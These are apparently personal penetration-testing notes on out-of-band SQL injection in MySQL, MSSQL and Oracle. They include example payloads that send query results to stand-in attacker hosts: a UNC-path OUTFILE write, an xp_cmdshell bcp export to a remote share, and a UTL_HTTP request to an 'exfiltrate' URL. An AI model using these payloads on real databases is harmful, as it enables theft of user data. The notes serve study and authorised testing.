# OOB SQL Injection – Personal Notes

Out-of-Band SQL Injection is useful when no query output is returned but the database can write files or communicate externally.

## MySQL / MariaDB
Uses file read/write features.

- SELECT ... INTO OUTFILE
- LOAD_FILE()

Example:
SELECT sensitive_data FROM users INTO OUTFILE '/tmp/out.txt';

UNC path (Windows):
1'; SELECT @@version INTO OUTFILE '\\\\ATTACKER_IP\\logs\\out.txt'; --

Key indicators:
- @@secure_file_priv empty or NULL
- DB has filesystem write permissions

## MSSQL
Uses OS-level or bulk features.

- xp_cmdshell
- OPENROWSET
- BULK INSERT

Example:
EXEC xp_cmdshell 'bcp "SELECT sensitive_data FROM users" queryout "\\IP\share\out.txt" -c -T';

## Oracle
Uses network and file packages.

- UTL_HTTP
- UTL_FILE
- DBMS_LDAP

Example:
UTL_HTTP.BEGIN_REQUEST('http://attacker/exfiltrate?data=' || sensitive_data);

## Notes
- Useful when UNION / error-based SQLi fails
- File write or outbound network = high impact
- Always enumerate DB capabilities first
